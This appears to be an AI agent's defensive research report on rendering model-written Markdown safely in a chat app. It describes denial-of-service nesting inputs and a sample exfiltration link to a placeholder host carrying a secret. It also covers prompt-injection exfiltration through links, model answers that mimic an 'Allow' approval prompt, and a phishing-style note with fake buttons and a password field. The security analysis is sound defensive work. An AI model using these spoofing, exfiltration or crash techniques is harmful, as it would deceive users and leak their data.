Attributes left in P1 output are only ones the file writes from fixed values: `class`, `dir`, `scope`, `start`. P2 and P3 leave `align` and `start`.

### B. The realistic corpus (run)

35 answers: `corpus.ts`. Full outputs for the four renderers: `/private/tmp/claude-501/s/335691195450/scratchpad/render2/out/corpus.json`. Chromium results: `out/browser.json`. Screenshots: `out/pick-p1-760-b.png`, `out/pick-today-760-b.png`, `out/pick-p1-320-a.png`, `out/rtl.png`.

- **Chromium totals over the corpus.** Today: 22 focusable elements and 18 links. P1, P2, P3: 0 and 0. No renderer caused a request under the app's CSP.
- **Same text as today in 18 of 35 for P1, 27 for P2 and 28 for P3 (whitespace ignored), and every P1 difference is one of six deliberate ones:** the language label on a code block, `[x]` for a checkbox, the address after a link, the address after an image, a shown link definition, raw HTML as typed. P2 and P3 score higher only because they show no language label and no link definition.
- **Where a prototype looks worse than today.** Answer 20, the raw HTML models really write: today shows keys, subscripts and a collapsed "Advanced steps". P1 and P2 show `Press <kbd>Ctrl</kbd>+<kbd>Alt</kbd>+<kbd>Del</kbd>`. P3 shows clean text but loses meaning: "H2O" and "20 m2". A long link in a sentence is heavier to read: `Exchange Online limits (https://learn.microsoft.com/en-us/office365/servicedescriptions/...)`.
- **Where a prototype is better than today.** Right-to-left answers: today leaves Arabic paragraphs left-aligned with the full stop at the wrong end. P1 with `dir="auto"` reads correctly, and an address inside Arabic text stays in one piece (`out/rtl.png`). An unused link definition is visible in P1 and hidden everywhere else.
- **Model mistakes behave the same in all four,** because marked decides them: an unclosed fence turns the rest of the answer into code. Unclosed `**` stays as typed. A table row with too many cells silently loses the extra cell ("on call" vanishes from answer 16). `2*3*4` becomes 2, italic 3, 4. A list that restarts at 5 keeps its 5 only because `start` survives: a strict no-attribute allowlist, as the first round's option 2 was, renumbers step 3 after a code block as 1.
- **A saved answer on the note page will differ from the answer it came from** (Task 11): its links become clickable, an image's address disappears, raw HTML comes alive (`<details>` collapses, `<button>` is a real button), task boxes become checkboxes, headings sit one level higher, link definitions vanish, and right-to-left text loses its direction.

### C. Limits and failure (run)

**Cause of the `RangeError`.** marked's block tokenizers `blockquote` and `list` call `lexer.blockTokens` on their own content, and the inline tokenizers `emStrong` and `del` call `lexer.inlineTokens`, with no depth limit. Node 24, default stack (`render2/deep.mjs`):

| Input | Deepest that lexes | Throws at | Frames |
|---|---|---|---|
| `>` repeated | 2,560 | 2,624 | `blockquote`, `blockTokens` |
| `> ` repeated | 3,200 | 3,264 | same |
| `- ` or `1. ` repeated on one line | 2,112 | 2,176 | `list`, `blockTokens` |
| `> - ` repeated | 880 | 896 | both |
| nested `*a ... a*` | 1,504 | 1,536 | `emStrong`, `inlineTokens` |
| alternating `*` and `**` | 880 | 896 | same |
| nested `~~` | 1,984 | 2,016 | `del`, `inlineTokens` |
| `[` repeated, nested links, nested images, parentheses, `<div>` repeated | 262,144, no throw | | not recursive |

An indented list does not throw. It is quadratic: 500 levels (250 KB) takes 0.5 s and the token tree holds 84 million characters of `raw`. 1,000 levels takes 3.9 s. 2,000 levels (4 MB) takes 30 s and 2.7 GB of heap, with 5.3 billion characters of `raw` (`render2/abort.mjs`).

**Cause of the first round's worker crash.** Heap exhaustion in the lexer, not React. With `--max-old-space-size=2000` the same input ends in `FATAL ERROR: ... JavaScript heap out of memory`. The first round's worker lexed it once per variant in one process with a 4.5 GB limit. Inferred from that reproduction, not from the original crash log.

**A new failure, specific to building elements.** Unguarded P1 in Chromium 159 (`render2/deepreact.mjs`): 2,000 nested quotes mount. 2,500 crash the tab ("Target crashed"). The HTML parser caps nesting at 512 (today's renderer gave depth 511 on the same input), and `createElement` has no cap. An error boundary cannot catch a tab crash.

**The guard** (`guard.ts`): a length cap of 1,048,576 characters. A linear pre-scan that refuses any line whose leading run of spaces, tabs and `>` passes 64 columns, which stops the quadratic list before the lexer sees it. A `try` around lex and render, which catches the stack overflow. A depth cap of 32 on the parsed tree: in the walker for P1, on the token tree and then the sanitized DOM for P2 and P3. Any of the four gives the text as sent in a `pre-wrap` element.

Largest and deepest that render, with the guard: 1,048,576 characters. 31 list levels, 31 quote levels (32 for P2 and P3), 31 nested emphasis (62 for P2 and P3). The deepest realistic answer in the corpus uses 6 list levels.

Time in Chromium 159, render then layout, median of three, realistic text (`out/browser.json`):

| Size | Today | P1 | P2 | P3 |
|---|---|---|---|---|
| 10 KB | 3 + 2 ms | 2 + 2 | 3 + 2 | 3 + 2 |
| 100 KB | 19 + 17 | 13 + 18 | 25 + 17 | 26 + 17 |
| 1 MiB | 191 + 171 | 124 + 193 | 253 + 178 | 253 + 184 |

jsdom agrees on the order: at 1 MiB, today 646 ms, P1 183, P2 989, P3 995.

Hostile inputs, guarded, Chromium: every one of 19 gave plain text or a harmless render, none threw. Worst times: nested emphasis and strikethrough at 0.46 to 0.57 s (the lexer runs until its stack overflows, then the `try` catches it), 100,000 one-line paragraphs 0.49 to 0.71 s rendered, the 4 MB list 0.19 s as plain text. Today's renderer on the same list: 8 of 18 throw `RangeError`.

**Is an error boundary needed as well?** Yes, as a second net. Run in Chromium: an answer that throws while rendering, with no boundary, removed the whole React root (page heading gone, 1 element left). With a boundary around the answer the heading stayed and one sentence replaced the answer. The guard closes every case found, but its `try` only covers the function's own call. The log replays the same answer on reload (Task 10), so a miss without a boundary is a conversation nobody can open.

### D. Libraries against hand-written code

All figures run today in `/private/tmp/claude-501/s/335691195450/scratchpad/render2/libs/` with `npm install --ignore-scripts` into empty projects and esbuild 0.25, React external. Versions and downloads from `npm view` and `api.npmjs.org` (week of 2026-11-27 to 2026-12-03). Advisories from `gh api repos/<repo>/security-advisories` and `gh api advisories?affects=<package>`.

| | react-markdown | markdown-to-jsx | marked-react | streamdown |
|---|---|---|---|---|
| Version, date | 10.1.0, 2025-03-07 | 9.11.0, 2026-11-23 | 4.0.1, 2026-11-16 | 2.8.1, 2026-11-24 |
| Releases in 12 months | 0 | 57 | 2 | 17 |
| Weekly downloads | 60.5 M | 6.7 M | 0.19 M | 11.6 M |
| Stars | 15,949 | 2,394 | 99 | 5,801 |
| Advisories | none on the package. One on its dependency `mdast-util-to-hast` (GHSA-4fh9-h7wg-q85m, 2025-12-02, class attribute) | 2 XSS: GHSA-4wx3-54gh-9fr9 (2024, fixed 7.4.0), GHSA-ccrp-c664-8p4j (2020) | none | none |
| Packages beyond React | 84, or 101 with `remark-gfm` (needed for tables, task lists, strikethrough, bare links) | 1 | 3 (brings its own marked 17.0.6) | 118 |
| `node_modules` beyond React | 8.1 MB, 9.2 with GFM | 4.1 MB | 0.7 MB | 10.9 MB |
| Bundle, min / gzip | 120 / 37 KB. With GFM 166 / 51 KB | 72 / 28 KB | 82 / 28 KB, or 41 / 15 KB if it could share the app's marked | 574 / 173 KB |
| Raw HTML by default | shown as escaped text. `skipHtml` drops it | rendered: `<button>`, `<details>` come out live | shown as escaped text | parsed and sanitized: `<span tabindex="1">` and `<details open>` survive |
| Links and images by default | `<a href>`, `<img src>`. `javascript:` emptied by `urlTransform` | `<a href>`, `<img src>` | `<a href target="_blank">`, `<img src>` | link becomes a `<button>` opening its own warning dialog. `<img src>` loads |
| Can links and images be text with the whole address? | yes: `components={{ a, img }}` and `urlTransform={(u) => u}` | yes: `overrides`. `disableParsingRawHTML` mangles escaped tags (`href="..." (https://x.example/?d=SECRET%22)`) | yes: `renderer.link`, `renderer.image` | yes: `components`. Styling needs Tailwind: bold is a `span` with class `font-semibold` |
| 5,000 `>` | `RangeError` | builds a 5,000-deep tree | `RangeError` | `RangeError` |
| 500-level list | 1.9 s | 26 ms | 0.17 s | 2.0 to 2.7 s |
| Agrees with marked 18.3 on the corpus | no: renders footnotes, and makes `*.md or **/*.md` italic | no: same two | yes on every answer | no: same two, and raw HTML renders |

Newer packages aimed at model output, checked on npm: `@assistant-ui/react-markdown` 0.14.26 (1.6 M weekly, 201 packages, wraps react-markdown), `@llm-ui/markdown` 0.13.3 (0.14 M weekly, last release 2025-02), `rehype-harden` 1.1.9 (11.5 M weekly, the URL-prefix allowlist streamdown uses), `remend` 1.5.1 (19 M weekly, closes unfinished Markdown while streaming). None changes the picture. streamdown's strengths are streaming repair and a link warning dialog. This page gets whole blocks, not token deltas, and its plan forbids clickable links.

**Judgement.** Hand-written is better here, for four run reasons and one rule.
1. No library removes the need for the guard. Three of four throw on deep quotes and the fourth builds the tree that crashes the tab.
2. Every library needs the same overrides P1 already is: link, image, checkbox, heading level.
3. The only library that parses like marked is marked-react, which is P1 written by someone else: 99 stars, and it pins marked 17, so the app would ship two markeds or wait on its upgrade. The others would make a saved answer look different on the note page (footnotes, stray italics).
4. Size: 1.3 KB against 15 to 173 KB.
5. The plan adds no dependency.

**The honest cost of the walker.** marked's release notes (read with `gh api repos/markedjs/marked/releases`): 13.0.0 (2024-06) added the Checkbox and TableRow tokens and cell `align`. 15.0.0 (2024-11) moved HTML escaping from tokenizers to renderers, which changes what a text token's `text` holds. 17.0.0 (2025-11) moved the checkbox into the list tokenizer and turned loose list text into paragraphs. A 16 minor added the `def` token. 12, 14, 16 and 18 left token shapes alone. So roughly one upgrade in two touches what a walker reads. The repo pins marked exactly, and the corpus test is the check to rerun on an upgrade. P2 is not exempt: 13 and 14 changed the renderer signatures it overrides.

### E. Links

**1. The residual: an address a person can copy.** Full table and sources in the appendix. In short (read by a research agent today, three claims re-read by me):
- Clickable with a filter is the norm. ChatGPT checks the exact URL against an independent crawl index and shows "Check this link is safe" with open and copy for the rest (OpenAI, 2026-01-28). Microsoft 365 Copilot removes links not found in grounding data and runs Safe Links at click time. Gemini removes only Safe Browsing hits, and Google closed the one-click link report as "Won't Fix (Infeasible)" (Checkmarx, 2025-12-04). Notion asks approval for "suspicious" links. GitLab Duo allows relative URLs only. Salesforce Agentforce uses an admin list of trusted URLs.
- Plain text has one precedent. Amazon Q Business replaced URLs with "[URL not displayed]" in 2023. Its successor, Amazon Quick, shows URLs as plain text unless an admin turns on "Clickable external links" (AWS docs, re-read today). Users reported the plain text as a bug.
- Measurements: about 1% of visits with a Google AI summary included a click on a link in it (Pew, March 2025, 900 adults). Under 1% click-through in ChatGPT's main answer in a leaked, unverified file (2025-11). Both measure ordinary citations, not a lure. Nothing found on how often people copy an address shown as text, and no confirmed real-world exfiltration through a clicked or pasted link: every case is a researcher's demonstration.
- No guidance says plain text is sufficient or insufficient (OWASP LLM01 and LLM05, NCSC 2025-12, MSRC 2025-07 read).
- Inference: plain text removes the one-click path and leaves a slower one that needs select, copy, paste and Enter. The plan's rule is at the strict end and defensible. Its cost is usefulness, which E2 addresses for the links that matter most here.

**2. A link to a note inside the app.** Feasible, and worth it.
- Facts (read): the note page is `/notes/:id` (`apps/web/src/main.tsx:57`), `notePath` gives `/notes/<uuid>` for shared notes and `/personal/notes/<uuid>` for personal ones (`apps/web/src/notes.ts:66`). The model sees each note's `id`, `path` and `title` from `list_notes`, `read_note` and `search_notes` (`apps/server/src/connector/tools.ts:290-330`). `GET /api/notes/:id` only reads (`apps/server/src/http/routes/notes.ts:121`), and answers 404 for a note the person may not read. A `tool` event carries only `name` and `ok` (`apps/server/src/assistant/turn.ts:48`), so the page cannot build citations from tool results today.
- What could go wrong: text that names one note and an address that is another. A query or fragment carrying text (other vendors' internal links were abused through a prefilled-prompt query, per search summaries of "Reprompt" and "RovoBlast", 2026, not read). A link to `/assistant/...`, `/notes/<id>/edit`, `/personal/...`, `/invite/...`, `/consent`. A focusable element back in the transcript. A member's note titled "Allow".
- **The narrowest safe rule.** A Markdown link whose address matches exactly `^/notes/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$` is a candidate. No query, no fragment, no other route, no absolute address. The page asks `GET /api/notes/<id>` for at most 10 distinct ids per answer. On 200 it draws a React Router `Link` whose text is the page's own word and the note's real title from the server, for example "Note: Leave policy", and it ignores the model's link text. On anything else it draws the text and address as for any other link. The link goes nowhere but the note page, which the person could reach from the list.
- What it leaves: the note page renders the note with today's renderer, so a link inside that note is clickable (section H). The id reaches only this server. The link is focusable, which matters less once the approval is outside the transcript and takes focus itself.
- Stronger, and not for this plan: the server names the notes a run read in its `tool` events and the page draws "Notes read for this answer" from those, never from model text. That is how Amazon Q builds citations. It changes the event shape in Task 4.

**3. A "copy address" control.** It hurts. It turns select, copy, paste into one press, which is the step the plan removes. The two products that offer one (OpenAI's dialog, streamdown's copy of it) put it behind a warning that shows the whole address. Do not add one. Selecting the text still works.

### F. Passing for the page (threat 3)

Run: the lookalike answer (corpus 32) draws "**Assistant wants to change a note**", a path and "**[ Don't allow ] [ Allow ]**" identically in all four renderers (`out/pick-p1-760-b.png`). No renderer closes it.

What the literature supports (read by a research agent, sources in the appendix), and my inference from it:

| Measure | Cost | Evidence |
|---|---|---|
| Draw the approval outside the transcript, from the event, never from model text | Moving one element. A fixed panel must not cover a focused item: WCAG 2.4.11, so reserve layout space | The trusted-UI literature says pixels inside the content area cannot be trusted (Lawrence 2017). The agent-consent work asks for the approval to be drawn by a trusted mediator from the real action (Weng, arXiv 2606.02668, 2026; OWASP Agentic ASI09). The plan already binds the buttons to the event, so a lookalike has no working button. No user study measures placement in chat UIs: nothing found |
| Between the transcript and the message box, not a modal dialog | None beyond the above | Inference. A modal blocks reading the transcript the change is about. `role="alertdialog"` is what ARIA 1.2 names for a message that takes focus and needs a response, and it expects a modal. A labelled `region` with the heading focused, as the plan has it, is the lighter form. An accessibility audit should choose between them |
| A page-written heading per turn, answers' headings capped below it | A heading level: answers start at h3. One line of copy per speaker | Bailey 2026 (Smashing) and MUI's chat guidance both give each message a page-written speaker label. WCAG 1.3.1 and 1.4.1: side or colour alone is not enough. An answer can still write "System said:" in its body, so the heading level and the container carry the difference, in browse mode only |
| A container style the page's chrome never uses | A border and a label in the stylesheet | Weak alone: users do not reliably notice location or styling cues (Jackson 2007, 27 users; Stark 2022 knows of no study showing they do). Worth having as the visual half of the heading |
| One sentence, once: changes are only ever asked for in the panel | One line of copy | Stark's negative-indicator argument. No measurement |
| Keep approvals rare and the diff unhidden | Already in the plan | Habituation is measured: people accepted 93% of permission prompts (Anthropic, 2026-03), and approved about one in three malicious requests in a 40,000-run browser game (The Register, 2026-08, not a controlled study) |

**What `role="log"` with `aria-live="polite"` announces.** Read: only the added nodes, when the user is idle (`aria-atomic` false, `aria-relevant` "additions text"). MDN, re-read today: "Live regions are typically announced as plain text, so links, buttons, and other semantics in the updated content may not be conveyed". So a real Allow button appended to the log and the word "Allow" in an answer can sound the same. Soueidan 2024: "If a notification contains an interactive element, it should not be a live region." That is a second, independent reason to draw the approval outside the log. Long answers: JAWS with Chrome announces "at first break", VoiceOver on macOS did not announce polite regions during read-all (Roselli, 2026-01). No source tested a long node appended to a log on all four screen readers, and I ran none.

**WCAG 2.2.1 Timing Adjustable (A).** Re-read today: a time limit includes "the expiration of a window of opportunity for a user to react to a request for input", and the person must be able to turn it off, adjust it, or be warned and given 20 seconds to extend, unless the limit is essential. The approval expires after `ASSISTANT_APPROVAL_SECONDS` (default 300, `packages/core/src/config/assistant.ts:57`). The plan shows the time left but offers no extension. Whether "the assistant can simply ask again" satisfies it is a question for an audit. Flag it to the owner.

### G. Accessibility and reading (run in Chromium unless marked)

- **Structure.** P1's accessibility tree (`out/browser.json`, `aria`): headings by level, `list` and `listitem` nested correctly, `table` with `columnheader` and `cell`, `code` for code. P2 and P3 give the same tree without `scope`.
- **Headings.** With turn labels at h2, an answer's `#` is h3. An answer cannot produce h1 or h2 in any prototype.
- **Tables.** Every `th` is a column header. Markdown has no row headers. `.markdown table { display: block }` (`styles.css:298`) kept table semantics in Chromium. Safari has dropped them for `display: block` tables in the past: not run.
- **Code blocks.** The language label is plain text before the code ("html", then the code). At 320 CSS px the page does not scroll sideways in any renderer, and a long line scrolls inside its `pre`. WCAG 1.4.10 allows a section to scroll when the page does not. Code is arguable under the exception, not named in it (read).
- **A real defect at 320 px, in today's stylesheet too.** A nine-column table breaks every word one letter per line ("L / o / n / d / o / n", `out/pick-p1-320-a.png`), because `.markdown { overflow-wrap: anywhere }` applies inside cells. It passes the no-sideways-scroll test and cannot be read.
- **Styles the one stylesheet lacks:** `.answer.plain { white-space: pre-wrap; overflow-wrap: anywhere }`. `.answer .lang { display: block }` with the muted colour. `.answer .right` and `.center` for cell alignment (P1 only). `.markdown th, .markdown td { overflow-wrap: normal }` so a wide table scrolls in its own box. The speaker label and the answer container from section F. Inline `code` inherits the browser's 13 px monospace and looks small beside 16 px text: a base problem.
- **Task lists.** "[x] Account created" is read as typed. "Done:" and "Not done:" would read better and are a copy decision.
- **A link shown as text with its address.** The tree holds one paragraph of text. Read, not run: JAWS reads a URL as "H T T P S colon slash slash" then words. NVDA at default settings skips most punctuation. Output depends on the user's punctuation level. No guidance found on raw URLs as non-link text. WCAG 2.4.4 is about links and does not apply. Putting the address last in its sentence, as the prototypes do, lets a listener skip on.
- **Direction.** `dir="auto"` on blocks and `bdi` around addresses are in P1 and shown in `out/rtl.png`. Inference: `dir="auto"` lets an answer choose a block's base direction with its first letter. Addresses are isolated and bidi controls are marked, so the reordering left is the ordinary kind.

### H. Other things the owner should know

- **The note page, today (run, `render2/notepage.mjs`, `out/notepage-today.png`).** A note holding `<button>Delete this note</button>`, `<button tabindex="1">Allow</button>`, `<dialog open>` and `<input type="password" placeholder="Password">` renders on the note page with buttons whose colour, radius, size and padding equal the app's own Edit button, a framed dialog box reading "Your session has expired. Sign in again at ...", a password field, and the first Tab press landing on the note's "Allow". The controls do nothing: no script, no form. It is a phishing surface one member can put on another member's screen. It is outside this plan, which says so for the saved answer. A focus trap needs script and was not found: inferred, my Tab check was not conclusive.
- **The same note page throws on `>` repeated 2,624 times or more,** and the route's `errorElement` replaces the page. Base problem, one line.
- **The fix for both is the same function.** If the note page later moves to `renderAnswer` plus real links, the vault's test must allow nothing new: P1 imports only marked and react, both already listed. That is a decision about how much HTML members may write in notes, not a rendering question.
- **Models write `<br>` in table cells constantly.** P1 and P2 turn that one tag into a line break. Without it every such table shows `<br>` as text.
- **One line in the assistant's instructions asking for Markdown without HTML** would remove most of the raw-HTML ugliness in section B. I did not find where the instructions are set (`grep` for "system prompt" in `apps/server/src/assistant` found nothing).
- **Entities.** marked 18 leaves `&amp;` and `&pound;` undecoded in a text token. A walker that forgets this shows "AT&amp;T". P1 decodes one entity at a time through a detached `textarea`, whose pattern admits no tag. A fixed table of names is the alternative and missed `&pound;` on the first try.

### What I could not verify

- **WebKit and Firefox.** Not run. Playwright 1.65.1 wants `webkit-2388` and only 2336 and 2370 are installed. To verify: `pnpm exec playwright install webkit firefox`, then `render2/browser.mjs` and `deepreact.mjs` with `webkit.launch()` and `firefox.launch()`. The stack depths, the 512 parser cap and the deep-tree crash are engine-specific.
- **Screen readers.** None run. Every announcement claim is from cited tests, some from 2014 to 2023. To verify: the built page with NVDA, JAWS, VoiceOver and TalkBack.
- **The chat page does not exist.** Boundary and root behaviour were run on a stand-in page with React 19.3.1, not on `Chat.tsx`.
- **Vendor behaviour.** Nothing was tested in a live product. Aim Security's EchoLeak page and two news pages returned 403. NIST AI 100-2, Google SAIF, and the Rovo and Reprompt reports were not read.
- **The first round's crash** is explained by reproduction under a lowered heap limit, not from its own log.
- **Whether a separate approval region reduces successful spoofing.** No study found. The recommendation rests on the buttons being bound to the event.
- **Statistical weight of the timings.** Three runs each on one machine, headless. The order between renderers was the same in jsdom and Chromium.

### Appendix: sources for E and F

Links in model output (read 2026-12-04 by a research agent unless marked):
- OpenAI: https://openai.com/index/ai-agent-link-safety (2026-01-28). https://embracethered.com/blog/posts/2023/openai-data-exfiltration-first-mitigations-implemented/ (2023-12-20).
- Anthropic: https://platform.claude.com/docs/en/agents-and-tools/tool-use/web-fetch-tool (fetch only URLs already in the conversation). https://claude.com/docs/cowork/guide/web-links (shows the address in full before a fetch). https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images/ (2023-08-01). No page found on how claude.ai, the desktop app, Claude in Slack or Claude Code render links in answers.
- Microsoft: https://www.microsoft.com/msrc/blog/2025/07/how-microsoft-defends-against-indirect-prompt-injection-attacks (2025-07-29). https://simonwillison.net/2025/Jun/11/echoleak/ (reference-style links bypassed the filter). https://techcommunity.microsoft.com/t5/microsoft-defender-for-office/safelinks-protection-for-links-generated-by-m365-copilot-chat/ba-p/4396828 (2025-05-05).
- Google: https://blog.google/security/mitigating-prompt-injection-attacks/ (2025-06-13). https://checkmarx.com/zero-post/exploiting-markdown-injection-in-ai-agents-microsoft-copilot-chat-and-google-gemini/ (2025-12-04).
- Slack: https://www.promptarmor.com/resources/data-exfiltration-from-slack-ai-via-indirect-prompt-injection (2024-08). Slack's guardrails page names "URL filtering" with no detail.
- Notion: https://www.promptarmor.com/resources/notion-ai-unpatched-data-exfiltration (2026-01-07). https://www.notion.com/help/how-notion-protects-against-prompt-injection-risks.
- GitHub: https://www.legitsecurity.com/blog/camoleak-critical-github-copilot-vulnerability-leaks-private-source-code (2025-09-30, images disabled, links not mentioned).
- Amazon: https://embracethered.com/blog/posts/2024/aws-amazon-q-fixes-markdown-rendering-vulnerability/ (2024-01-18). https://docs.aws.amazon.com/quick/latest/userguide/manage-agent.html (re-read by me).
- Others: https://simonwillison.net/2025/Sep/26/agentforce/. https://simonwillison.net/2025/May/23/remote-prompt-injection-in-gitlab-duo/. https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/. https://streamdown.ai/docs/link-safety.
- Measurements: https://www.pewresearch.org/short-reads/2025/07/22/google-users-are-less-likely-to-click-on-links-when-an-ai-summary-appears-in-the-results/. https://martech.org/almost-no-one-is-clicking-on-chatgpt-links/ (2025-11-18, leaked and unverified).

Page structure and accessibility:
- https://textslashplain.com/2017/01/14/the-line-of-death/. https://emilymstark.com/2022/12/18/death-to-the-line-of-death.html. https://mrd0x.com/browser-in-the-browser-phishing-attack/. Jackson et al. 2007, https://www.microsoft.com/en-us/research/publication/an-evaluation-of-extended-validation-and-picture-in-picture-phishing-attacks/.
- https://checkmarx.com/zero-post/turning-ai-safeguards-into-weapons-with-hitl-dialog-forging/ (2025-12-16). https://arxiv.org/html/2606.02668 (2026-06-01). https://genai.owasp.org/agentic-applications-2026/asi09-human-agent-trust-exploitation/. https://www.anthropic.com/research/claude-code-auto-mode (2026-03-25).
- https://www.w3.org/TR/wai-aria-1.2/. https://developer.mozilla.org/en-US/docs/Web/Accessibility/ARIA/Guides/Live_regions (re-read by me). https://www.sarasoueidan.com/blog/accessible-notifications-with-aria-live-regions-part-2/. https://adrianroselli.com/2026/01/live-region-support.html. https://www.w3.org/WAI/ARIA/apg/patterns/alertdialog/. https://smashingmagazine.com/2026/11/making-immersive-llm-chat-experiences-more-accessible/. https://mui.com/x/react-chat/accessibility/.
- WCAG 2.2 Understanding documents under https://www.w3.org/WAI/WCAG22/Understanding/: `timing-adjustable` (re-read by me), `reflow`, `focus-not-obscured-minimum`, `status-messages`, `info-and-relationships`, `use-of-color`, `link-purpose-in-context`.
- https://elevenways.be/en/articles/screenreaders-special-characters (2023-03-17) for how a URL is read.

### Files

- Prototypes and guard: `/private/tmp/claude-501/s/335691195450/scratchpad/render2/src/` (`p1-tokens.ts`, `p23-html.ts`, `guard.ts`, `corpus.ts`, `hostile.ts`, `probe.test.ts`, `limits.test.ts`, `browser-entry.ts`).
- Results: `/private/tmp/claude-501/s/335691195450/scratchpad/render2/out/` (`corpus.json`, `limits-jsdom.json`, `browser.json`, screenshots, `gallery-*.html`).
- Scripts: `/private/tmp/claude-501/s/335691195450/scratchpad/render2/` (`deep.mjs`, `abort.mjs`, `browser.mjs`, `deepreact.mjs`, `shots.mjs`, `notepage.mjs`).
- Library runs: `/private/tmp/claude-501/s/335691195450/scratchpad/render2/libs/` (`run-lib.mjs`, `agree.mjs`, `out-*.json`, one installed project per library).
